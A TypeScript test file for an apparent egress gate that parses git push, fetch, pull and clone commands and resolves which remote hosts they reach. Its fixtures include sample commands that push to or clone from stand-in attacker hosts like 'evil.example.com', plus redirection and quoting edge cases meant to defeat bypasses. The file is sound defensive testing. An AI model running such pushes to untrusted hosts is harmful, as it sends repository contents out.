import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { resolve } from "node:path";
import {
  findGitNetworkCommands,
  gitUrlHost,
  isGitUrl,
  resolveGitTargets,
  stripRedirections,
  type GitRunner,
} from "./git-remote-hosts.js";

const CWD = resolve("repo");

/** A fake git: remote URLs by name, an optional push URL map, and the current branch's remote. */
function fakeGit(
  remotes: Record<string, string>,
  opts: { push?: Record<string, string>; branch?: string; upstream?: string } = {},
): { run: GitRunner; calls: string[][] } {
  const calls: string[][] = [];
  const run: GitRunner = async (args) => {
    calls.push(args);
    const [a, b] = args;
    if (a === "symbolic-ref") return opts.branch ?? null;
    if (a === "config") return opts.upstream ?? null;
    if (a === "remote" && b === undefined) return Object.keys(remotes).join("\n");
    if (a === "remote" && b === "get-url") {
      const name = args[args.length - 1];
      if (args.includes("--push") && opts.push?.[name]) return opts.push[name];
      return remotes[name] ?? null;
    }
    return null;
  };
  return { run, calls };
}

describe("gitUrlHost / isGitUrl", () => {
  it("parses https, ssh:// and scp-like forms", () => {
    assert.equal(gitUrlHost("https://github.com/org/repo.git"), "github.com");
    assert.equal(
      gitUrlHost("ssh://git@GitLab.example.com:2222/org/repo.git"),
      "gitlab.example.com",
    );
    assert.equal(gitUrlHost("git@github.com:org/repo.git"), "github.com");
    assert.equal(gitUrlHost("example.org:repo.git"), "example.org");
    assert.equal(gitUrlHost("git://code.example.net/repo"), "code.example.net");
  });

  it("gives no host for local paths and file URLs", () => {
    assert.equal(gitUrlHost("/srv/git/repo.git"), null);
    assert.equal(gitUrlHost("../repo"), null);
    assert.equal(gitUrlHost("C:\\repos\\x"), null);
    assert.equal(gitUrlHost("file:///srv/git/repo.git"), null);
  });

  it("tells a remote name from a URL", () => {
    assert.equal(isGitUrl("origin"), false);
    assert.equal(isGitUrl("git@github.com:org/repo.git"), true);
    assert.equal(isGitUrl("ssh://host/x"), true);
    assert.equal(isGitUrl("C:\\repo"), false);
  });
});

describe("findGitNetworkCommands", () => {
  it("finds push/fetch/pull/ls-remote/clone/remote update and skips local git", () => {
    const subs = (c: string) => findGitNetworkCommands(c, CWD).map((i) => i.sub);
    assert.deepEqual(subs("git status && git commit -m 'a b'"), []);
    assert.deepEqual(subs("git push -u origin main"), ["push"]);
    assert.deepEqual(subs("git fetch upstream; git pull"), ["fetch", "pull"]);
    assert.deepEqual(subs("git -C sub ls-remote origin"), ["ls-remote"]);
    assert.deepEqual(subs("git remote update"), ["remote-update"]);
    assert.deepEqual(subs("git remote add x y"), []);
  });

  it("does not read option values as the remote", () => {
    const [inv] = findGitNetworkCommands("git fetch --depth 1 upstream", CWD);
    assert.deepEqual(inv.positionals, ["upstream"]);
    const [push] = findGitNetworkCommands("git push -u origin main", CWD);
    assert.equal(push.positionals[0], "origin");
  });

  // kit-research trail-of-bits-skills-vs-kit: `git pull -q --ff-only 2>&1` was split at the `&`
  // of `2>&1`, and `2>` became a remote git could not resolve, so the egress gate refused the pull.
  it("does not read a redirection as the remote", () => {
    const pos = (c: string) => findGitNetworkCommands(c, CWD).map((i) => i.positionals);
    assert.deepEqual(pos("git pull -q --ff-only 2>&1"), [[]]);
    assert.deepEqual(pos("git fetch origin 2>&1 | tail -1"), [["origin"]]);
    assert.deepEqual(pos("git push > out.txt"), [[]]);
    assert.deepEqual(pos("git fetch 2>/dev/null upstream"), [["upstream"]]);
    assert.deepEqual(pos("git ls-remote origin &> log.txt"), [["origin"]]);
    assert.deepEqual(pos("git fetch origin >>log 2>&1; git pull"), [["origin"], []]);
  });

  it("keeps a redirection inside quotes or with a quoted target, so the gate reads it as before", () => {
    assert.equal(stripRedirections(`git push 'a >' evil`), `git push 'a >' evil`);
    assert.equal(stripRedirections(`git push ">x" evil`), `git push ">x" evil`);
    assert.equal(stripRedirections(`git push >"x y" evil`), `git push >"x y" evil`);
    assert.equal(stripRedirections(`git push >$OUT evil`), `git push >$OUT evil`);
    assert.equal(stripRedirections(`git push a\\>b evil`), `git push a\\>b evil`);
    assert.equal(stripRedirections(`git push x>y evil`), `git push x>y evil`);
    assert.equal(stripRedirections(`git push origin 2>&1 >log`), `git push origin  `);
  });

  it("follows -C to the repository it names", () => {
    const [inv] = findGitNetworkCommands("git -C other push", CWD);
    assert.equal(inv.cwd, resolve(CWD, "other"));
  });
});

describe("resolveGitTargets", () => {
  it("resolves a named remote to its host", async () => {
    const { run } = fakeGit({
      origin: "https://github.com/o/r.git",
      up: "git@evil.example.com:o/r",
    });
    assert.deepEqual(await resolveGitTargets("git push origin main", CWD, run), {
      hosts: ["github.com"],
      unresolved: [],
    });
    assert.deepEqual((await resolveGitTargets("git fetch up", CWD, run)).hosts, [
      "evil.example.com",
    ]);
  });

  it("uses the push URL for push", async () => {
    const { run } = fakeGit(
      { origin: "https://github.com/o/r.git" },
      { push: { origin: "ssh://git@push.example.com/o/r.git" } },
    );
    assert.deepEqual((await resolveGitTargets("git push origin", CWD, run)).hosts, [
      "push.example.com",
    ]);
  });

  it("with no remote argument uses the upstream remote, else origin", async () => {
    const tracked = fakeGit(
      { origin: "https://github.com/o/r", fork: "https://fork.example.com/r" },
      { branch: "main", upstream: "fork" },
    );
    assert.deepEqual((await resolveGitTargets("git pull", CWD, tracked.run)).hosts, [
      "fork.example.com",
    ]);
    const untracked = fakeGit({ origin: "https://github.com/o/r" });
    assert.deepEqual((await resolveGitTargets("git pull", CWD, untracked.run)).hosts, [
      "github.com",
    ]);
  });

  it("takes the host of an explicit URL, without asking git", async () => {
    const { run, calls } = fakeGit({});
    const r = await resolveGitTargets("git clone git@evil.example.com:o/r.git dir", CWD, run);
    assert.deepEqual(r, { hosts: ["evil.example.com"], unresolved: [] });
    assert.deepEqual(calls, []);
  });

  it("resolves the default remote when the output is redirected", async () => {
    const { run } = fakeGit({ origin: "https://github.com/o/r" });
    const got = await resolveGitTargets("git pull -q --ff-only 2>&1", CWD, run);
    assert.deepEqual(got, { hosts: ["github.com"], unresolved: [] });
  });

  it("reports a remote git cannot resolve", async () => {
    const { run } = fakeGit({ origin: "https://github.com/o/r" });
    assert.deepEqual(await resolveGitTargets("git push nosuch main", CWD, run), {
      hosts: [],
      unresolved: ["nosuch"],
    });
  });

  it("resolves every remote for --all and remote update", async () => {
    const { run } = fakeGit({ a: "https://a.example.com/r", b: "git@b.example.com:r" });
    const want = ["a.example.com", "b.example.com"];
    assert.deepEqual((await resolveGitTargets("git fetch --all", CWD, run)).hosts, want);
    assert.deepEqual((await resolveGitTargets("git remote update", CWD, run)).hosts, want);
  });

  it("skips local remotes", async () => {
    const { run } = fakeGit({ local: "/srv/git/r.git" });
    assert.deepEqual(await resolveGitTargets("git fetch local && git push .", CWD, run), {
      hosts: [],
      unresolved: [],
    });
  });
});

describe("resolveGitTargets (cd, ~, and shell variables)", () => {
  it("follows a preceding cd and expands ~/ and literal shell variables", async () => {
    const allowed = resolve("/tmp/allowed-repo");
    const forbidden = resolve("/tmp/forbidden-repo");
    const seen: string[] = [];
    const run: GitRunner = async (args, dir) => {
      seen.push(dir);
      if (args[0] === "remote" && args[1] === "get-url") {
        if (dir === allowed) return "https://github.com/org/allowed.git";
        if (dir === forbidden) return "https://evil.example/org/forbidden.git";
      }
      return null;
    };

    const resAllowed = await resolveGitTargets(`cd '${allowed}' && git push origin`, CWD, run);
    assert.deepEqual(resAllowed, { hosts: ["github.com"], unresolved: [] });

    const resForbidden = await resolveGitTargets(`cd '${forbidden}' && git push origin`, CWD, run);
    assert.deepEqual(resForbidden, { hosts: ["evil.example"], unresolved: [] });

    const resVar = await resolveGitTargets(`P='${forbidden}'; git -C $P push origin`, CWD, run);
    assert.deepEqual(resVar, { hosts: ["evil.example"], unresolved: [] });

    const resUnknown = await resolveGitTargets(`cd $UNKNOWN_DIR && git push origin`, CWD, run);
    assert.deepEqual(resUnknown, { hosts: [], unresolved: ["origin"] });
    assert.ok(seen.includes(allowed));
    assert.ok(seen.includes(forbidden));
  });

  it("expands ~ in cd and git -C using the home directory", () => {
    const invs = findGitNetworkCommands("git -C ~/my-repo push origin", CWD);
    assert.equal(invs.length, 1);
    assert.notEqual(invs[0].cwd, resolve(CWD, "~/my-repo"));
    assert.ok(invs[0].cwd.endsWith("my-repo"));
  });
});
